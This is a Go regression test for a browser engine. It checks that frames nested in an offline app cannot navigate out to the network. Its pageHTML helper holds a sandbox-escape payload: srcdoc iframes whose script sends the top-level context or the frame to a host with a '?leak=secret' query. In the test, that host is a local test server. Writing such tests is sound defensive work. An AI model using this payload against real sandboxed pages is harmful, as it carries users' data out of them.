package engine

import (
	"net/http"
	"net/http/httptest"
	"sync/atomic"
	"testing"
	"time"

	"browser/profile"
	"browser/profile/widgets"
)

// A document nested in an offline app (here an about:srcdoc frame) must
// not leave the app by navigating the top-level context or its own frame
// to the network. Adapted from the reproductions by Gemini Neon and Codex
// (GPT-6.1 Sol) in the review of the local-apps branch.
func TestOfflineAppNestedNavigationBlocked(t *testing.T) {
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/page" {
			w.Header().Set("Content-Type", "text/html")
			_, _ = w.Write([]byte(pageHTML(r.Host)))
			return
		}
		hits.Add(1)
		w.Header().Set("Content-Type", "text/html")
		_, _ = w.Write([]byte("<!doctype html><title>escaped</title>"))
	}))
	defer srv.Close()
	host := srv.Listener.Addr().String()

	prof := profile.OpenInMemory()
	defer prof.Close()
	ws, err := prof.Widgets()
	if err != nil {
		t.Fatal(err)
	}
	app, err := ws.Create("Secret", widgets.Offline, nil, widgets.Made)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := ws.Apply(app.ID, widgets.Change{Write: map[string][]byte{"index.html": []byte(pageHTML(host))}}); err != nil {
		t.Fatal(err)
	}
	open := func(u string) {
		t.Helper()
		ld := prof.NewLoader()
		ld.AllowPrivateNetwork = true
		tp := newTestPage(t, true, func(c *Config) {
			c.newWindow = nil // the real JS engine
			c.Profile = prof
			c.Loader = ld
		})
		tp.load(u)
	}
	wait := func() int32 {
		for deadline := time.Now().Add(3 * time.Second); time.Now().Before(deadline) && hits.Load() < 2; {
			time.Sleep(20 * time.Millisecond)
		}
		return hits.Swap(0)
	}

	// Control: as a website, the same page does reach the server (the
	// top-level navigation and the nested frame navigation).
	open(srv.URL + "/page")
	if n := wait(); n == 0 {
		t.Fatal("control: the page never reached the server, so the test proves nothing")
	}
	open(app.ID.Origin() + "/")
	if n := wait(); n != 0 {
		t.Fatalf("an offline app's nested document reached the network (%d requests)", n)
	}
}

// pageHTML has a srcdoc frame that navigates the top-level context and a
// srcdoc frame holding a frame that navigates itself, both to host.
func pageHTML(host string) string {
	return `<!doctype html>
<iframe srcdoc="<script>top.location='http://` + host + `/top?leak=secret'</script>"></iframe>
<iframe srcdoc="<iframe srcdoc=&quot;<script>location='http://` + host + `/frame?leak=secret'</script>&quot;></iframe>"></iframe>`
}
